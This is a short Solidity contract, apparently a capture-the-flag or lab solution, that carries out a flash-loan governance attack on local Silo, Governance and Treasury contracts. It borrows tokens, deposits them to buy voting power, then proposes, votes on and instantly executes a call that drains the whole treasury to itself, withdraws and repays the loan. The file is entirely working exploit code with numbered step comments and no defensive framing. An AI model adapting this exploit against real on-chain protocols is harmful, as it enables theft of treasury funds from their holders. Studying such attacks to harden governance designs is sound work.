// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "./Silo.sol"; import "./Governance.sol"; import "./Treasury.sol"; import "./FlashLender.sol";
contract Attack is IFlashBorrower {
    Silo silo; Governance gov; Treasury treasury; FlashLender lender; Token usdc;
    constructor(address s,address g,address t,address l,address u){
        silo=Silo(s);gov=Governance(g);treasury=Treasury(t);lender=FlashLender(l);usdc=Token(u);
    }
    function attack() external {lender.flashLoan(100_000e18);}
    function onFlashLoan(uint amt,uint fee) external {
        usdc.approve(address(silo),amt);
        silo.deposit(amt);                            // 1. buy votes
        bytes memory data=abi.encodeCall(Treasury.drain,(address(this),usdc.balanceOf(address(treasury))));
        uint id=gov.propose(address(treasury),data);  // 2.
        gov.vote(id);                                 // 3. to vote with one's capital
        gov.execute(id);                              // 4. execute instantly
        silo.withdraw(amt);                           // 5. take USDC
        usdc.approve(address(lender),amt+fee);        // 6. repay a loan
    }
}
